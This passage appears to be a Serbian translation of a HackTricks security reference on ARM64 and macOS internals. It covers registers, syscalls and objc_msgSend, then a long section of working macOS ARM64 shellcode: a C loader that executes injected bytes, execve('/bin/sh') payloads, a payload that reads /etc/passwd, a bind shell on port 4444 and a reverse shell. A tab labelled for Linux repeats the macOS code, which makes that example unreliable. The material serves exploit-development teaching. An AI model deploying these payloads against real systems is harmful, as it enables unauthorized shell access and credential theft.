- Zastavice **`GE`** (veće ili jednako): Koriste se u SIMD operacijama (jedna instrukcija, više podataka), kao što su „paralelno sabiranje“ i „paralelno oduzimanje“. Te operacije omogućavaju obradu više podataka jednom instrukcijom.

  Na primer, instrukcija **`UADD8`** **sabira četiri para bajtova** (iz dva 32-bitna operanda) paralelno i čuva rezultate u 32-bitnom registru. Zatim na osnovu tih rezultata **postavlja zastavice `GE` u `APSR`**. Svaka GE zastavica odgovara jednom sabiranju bajtova i pokazuje da li je pri sabiranju tog para bajtova došlo do **prekoračenja**.

  Instrukcija **`SEL`** koristi te GE zastavice za izvršavanje uslovnih radnji.

#### <span class="translation-source-anchor" id="execution-state-registers"></span>Registri stanja izvršavanja

- Bitovi **`J`** i **`T`**: **`J`** treba da bude 0; ako je **`T`** 0, koristi se skup instrukcija A32, a ako je 1, koristi se T32.
- **Registar stanja IT bloka** (`ITSTATE`): To su bitovi 10–15 i 25–26. Oni čuvaju uslove za instrukcije unutar grupe sa prefiksom **`IT`**.
- Bit **`E`**: Označava **redosled bajtova**.
- **Bitovi režima i maske izuzetaka** (0–4): Određuju trenutno stanje izvršavanja. **Peti** bit označava da li se program izvršava kao 32-bitni (vrednost 1) ili 64-bitni (vrednost 0). Preostala četiri predstavljaju **režim izuzetka koji se trenutno koristi** (kada se izuzetak dogodi i obrađuje). Postavljena vrednost **označava trenutni prioritet** u slučaju da se tokom obrade pokrene drugi izuzetak.

<figure><img src="../../../images/image (1200).png" alt=""><figcaption></figcaption></figure>

- **`AIF`**: Određeni izuzeci mogu se onemogućiti pomoću bitova **`A`**, `I`, `F`. Ako je **`A`** 1, to znači da će se pokretati **asinhroni prekidi izvršavanja**. Bit **`I`** podešava odgovor na spoljne hardverske **zahteve za prekid** (IRQ). F se odnosi na **zahteve za brzi prekid** (FIR).

## macOS

### <span class="translation-source-anchor" id="bsd-syscalls"></span>BSD sistemski pozivi

Pogledajte [**syscalls.master**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master) ili pokrenite `cat /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/include/sys/syscall.h`. BSD sistemski pozivi imaju **x16 > 0**.

### <span class="translation-source-anchor" id="mach-traps"></span>Mach trapovi

U [**syscall_sw.c**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/kern/syscall_sw.c.auto.html) pogledajte `mach_trap_table`, a u [**mach_traps.h**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/mach/mach_traps.h) prototipove. Maksimalan broj Mach trapova je `MACH_TRAP_TABLE_COUNT` = 128. Mach trapovi imaju **x16 < 0**, pa brojeve sa prethodne liste morate pozivati sa **znakom minus**: **`_kernelrpc_mach_vm_allocate_trap`** je **`-10`**.

Možete i da pogledate **`libsystem_kernel.dylib`** u disasembleru da biste videli kako se pozivaju ovi (i BSD) sistemski pozivi:

```bash
# macOS
dyldex -e libsystem_kernel.dylib /System/Volumes/Preboot/Cryptexes/OS/System/Library/dyld/dyld_shared_cache_arm64e

# iOS
dyldex -e libsystem_kernel.dylib /System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64
```

Imajte na umu da **Ida** i **Ghidra** mogu da dekompajliraju i **pojedinačne dylib datoteke** iz keša tako što im se prosledi keš.

> [!TIP]
> Ponekad je lakše proveriti **dekompajlirani** kod iz **`libsystem_kernel.dylib`** **nego** proveravati **izvorni kod**, jer se kod za nekoliko sistemskih poziva (BSD i Mach) generiše pomoću skripti (pogledajte komentare u izvornom kodu), dok u dylib datoteci možete videti šta se poziva.

### <span class="translation-source-anchor" id="machdep-calls"></span>machdep pozivi

XNU podržava još jednu vrstu poziva, koja se naziva pozivima zavisnim od mašinske arhitekture. Brojevi tih poziva zavise od arhitekture i nije garantovano da će pozivi ili njihovi brojevi ostati nepromenjeni.

### <span class="translation-source-anchor" id="comm-page"></span>comm stranica

Ovo je memorijska stranica u vlasništvu kernela koja se mapira u adresni prostor svakog korisničkog procesa. Njena svrha je da prelaz iz korisničkog režima u prostor kernela bude brži nego pri korišćenju sistemskih poziva za usluge kernela koje se koriste toliko često da bi takav prelaz bio veoma neefikasan.

Na primer, poziv `gettimeofdate` čita vrednost `timeval` direktno sa comm stranice.

### objc_msgSend

Ova funkcija je česta u Objective-C i Swift binarnim datotekama jer prosleđuje poruku Objective-C objektu.

Parametri ([više informacija u dokumentaciji](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)):<sup>[[4]](#references)</sup>

- x0: self -> Pokazivač na instancu
- x1: op -> Selektor metode
- x2... -> Ostali argumenti pozvane metode

Dakle, ako postavite tačku prekida pre grananja ka ovoj funkciji, u lldb-u možete lako da utvrdite šta se poziva (u ovom primeru objekat poziva objekat iz `NSConcreteTask` koji će izvršiti komandu):

```bash
# Right in the line were objc_msgSend will be called
(lldb) po $x0
<NSConcreteTask: 0x1052308e0>

(lldb) x/s $x1
0x1736d3a6e: "launch"

(lldb) po [$x0 launchPath]
/bin/sh

(lldb) po [$x0 arguments]
<__NSArrayI 0x1736801e0>(
-c,
whoami
)
```

> [!TIP]
> Postavljanjem promenljive okruženja **`NSObjCMessageLoggingEnabled=1`** moguće je beležiti pozive ove funkcije u datoteci kao što je `/tmp/msgSends-pid`.
>
> Pored toga, ako postavite **`OBJC_HELP=1`** i pokrenete bilo koji binarni program, možete videti druge promenljive okruženja koje možete koristiti za **beleženje** određenih Objc-C radnji.

Kada se ova funkcija pozove, potrebno je pronaći pozvani metod naznačene instance. U tu svrhu obavlja se nekoliko pretraga:

- Obavi optimističku pretragu keša:
  - Ako uspe, gotovo je
- Pribavi runtimeLock (za čitanje)
  - Ako (realize && !cls->realized), realizuj klasu
  - Ako (initialize && !cls->initialized), inicijalizuj klasu
- Proveri sopstveni keš klase:
  - Ako uspe, gotovo je
- Pretraži listu metoda klase:
  - Ako se metod pronađe, popuni keš i gotovo je
- Proveri keš nadklase:
  - Ako uspe, gotovo je
- Pretraži listu metoda nadklase:
  - Ako se metod pronađe, popuni keš i gotovo je
- Ako (resolver), pokušaj razrešavanje metoda, pa ponovi postupak od pretrage klase
- Ako je izvršavanje i dalje ovde (= sve ostalo je bilo neuspešno), pokušaj prosleđivanje

### <span class="translation-source-anchor" id="shellcodes"></span>Shellcode-ovi

Za kompajliranje:

```bash
as -o shell.o shell.s
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib

# You could also use this
ld -o shell shell.o -syslibroot $(xcrun -sdk macosx --show-sdk-path) -lSystem
```

Da biste izdvojili bajtove:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done
```

Za novije verzije macOS-a:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/fc0742e9ebaf67c6a50f4c38d59459596e0a6c5d/helper/extract.sh
for s in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n $s | awk '{for (i = 7; i > 0; i -= 2) {printf "\\x" substr($0, i, 2)}}'
done
```

<details>

<summary>C kod za testiranje shellcode-a</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### Shell

Preuzeto [**odavde**](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s) i objašnjeno.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="with adr"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    ; We are going to build the string "/bin/sh" and place it on the stack.

    mov  x1, #0x622F  ; Move the lower half of "/bi" into x1. 0x62 = 'b', 0x2F = '/'.
    movk x1, #0x6E69, lsl #16 ; Move the next half of "/bin" into x1, shifted left by 16. 0x6E = 'n', 0x69 = 'i'.
    movk x1, #0x732F, lsl #32 ; Move the first half of "/sh" into x1, shifted left by 32. 0x73 = 's', 0x2F = '/'.
    movk x1, #0x68, lsl #48   ; Move the last part of "/sh" into x1, shifted left by 48. 0x68 = 'h'.

    str  x1, [sp, #-8] ; Store the value of x1 (the "/bin/sh" string) at the location `sp - 8`.

    ; Prepare arguments for the execve syscall.

    mov  x1, #8       ; Set x1 to 8.
    sub  x0, sp, x1   ; Subtract x1 (8) from the stack pointer (sp) and store the result in x0. This is the address of "/bin/sh" string on the stack.
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.

    ; Make the syscall.

    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

```

{{#endtab}}

{{#tab name="with adr for linux"}}

```armasm
; From https://8ksec.io/arm64-reversing-and-exploitation-part-5-writing-shellcode-8ksec-blogs/
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>Čitanje pomoću cat

Ovaj primer poziva `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)`. Registar `x1` pokazuje na vektor argumenata završen nulom, koji sadrži pokazivače na dva niza znakova.

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the execve syscall
    sub sp, sp, #48        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, cat_path
    str x0, [x1]           ; Store the address of "/bin/cat" as the first argument
    adr x0, passwd_path    ; Get the address of "/etc/passwd"
    str x0, [x1, #8]       ; Store the address of "/etc/passwd" as the second argument
    str xzr, [x1, #16]     ; Store NULL as the third argument (end of arguments)

    adr x0, cat_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


cat_path: .asciz "/bin/cat"
.align 2
passwd_path: .asciz "/etc/passwd"
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh-from-a-fork-so-the-main-process-is-not-killed"></span>Pozovite komandu pomoću sh iz račvanog procesa kako glavni proces ne bi bio prekinut

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the fork syscall
    mov x16, #2            ; Load the syscall number for fork (2) into x8
    svc 0                  ; Make the syscall
    cmp x1, #0             ; In macOS, if x1 == 0, it's parent process, https://opensource.apple.com/source/xnu/xnu-7195.81.3/libsyscall/custom/__fork.s.auto.html
    beq _loop              ; If not child process, loop

    ; Prepare the arguments for the execve syscall

    sub sp, sp, #64        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, sh_path
    str x0, [x1]           ; Store the address of "/bin/sh" as the first argument
    adr x0, sh_c_option    ; Get the address of "-c"
    str x0, [x1, #8]       ; Store the address of "-c" as the second argument
    adr x0, touch_command  ; Get the address of "touch /tmp/lalala"
    str x0, [x1, #16]      ; Store the address of "touch /tmp/lalala" as the third argument
    str xzr, [x1, #24]     ; Store NULL as the fourth argument (end of arguments)

    adr x0, sh_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


_exit:
    mov x16, #1            ; Load the syscall number for exit (1) into x8
    mov x0, #0             ; Set exit status code to 0
    svc 0                  ; Make the syscall

_loop: b _loop

sh_path: .asciz "/bin/sh"
.align 2
sh_c_option: .asciz "-c"
.align 2
touch_command: .asciz "touch /tmp/lalala"
```

#### Bind shell

Bind shell sa [https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s) na **portu 4444**<sup>[[2]](#references)</sup>

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_bind:
    /*
     * bind(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 0.0.0.0 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #104
    svc  #0x1337

call_listen:
    // listen(s, 2)
    mvn  x0, x3
    lsr  x1, x2, #3
    mov  x16, #106
    svc  #0x1337

call_accept:
    // c = accept(s, 0, 0)
    mvn  x0, x3
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #30
    svc  #0x1337

    mvn  x3, x0
    lsr  x2, x16, #4
    lsl  x2, x2, #2

call_dup:
    // dup(c, 2) -> dup(c, 1) -> dup(c, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Reverzni shell

Iz [https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s), reverzni shell ka **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_connect:
    /*
     * connect(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 127.0.0.1 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    movk x1, #0x007F, lsl #32
    movk x1, #0x0100, lsl #48
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #98
    svc  #0x1337

    lsr  x2, x2, #2

call_dup:
    // dup(s, 2) -> dup(s, 1) -> dup(s, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [daem0nc0re/macOS_ARM64_Shellcode - shell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s)
- [2] [daem0nc0re/macOS_ARM64_Shellcode - bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s)
- [3] [daem0nc0re/macOS_ARM64_Shellcode - reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s)
- [4] [Apple Developer - 712 Objc Msgsend](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)
- [5] [Arm - Referentni priručnik za Arm arhitekturu za arhitekturu A-profila](https://developer.arm.com/documentation/ddi0487/latest)
- [6] [Apple Platform Security - Integritet operativnog sistema](https://support.apple.com/guide/security/sec8b776536b/web)

{{#include ../../../banners/hacktricks-training.md}}
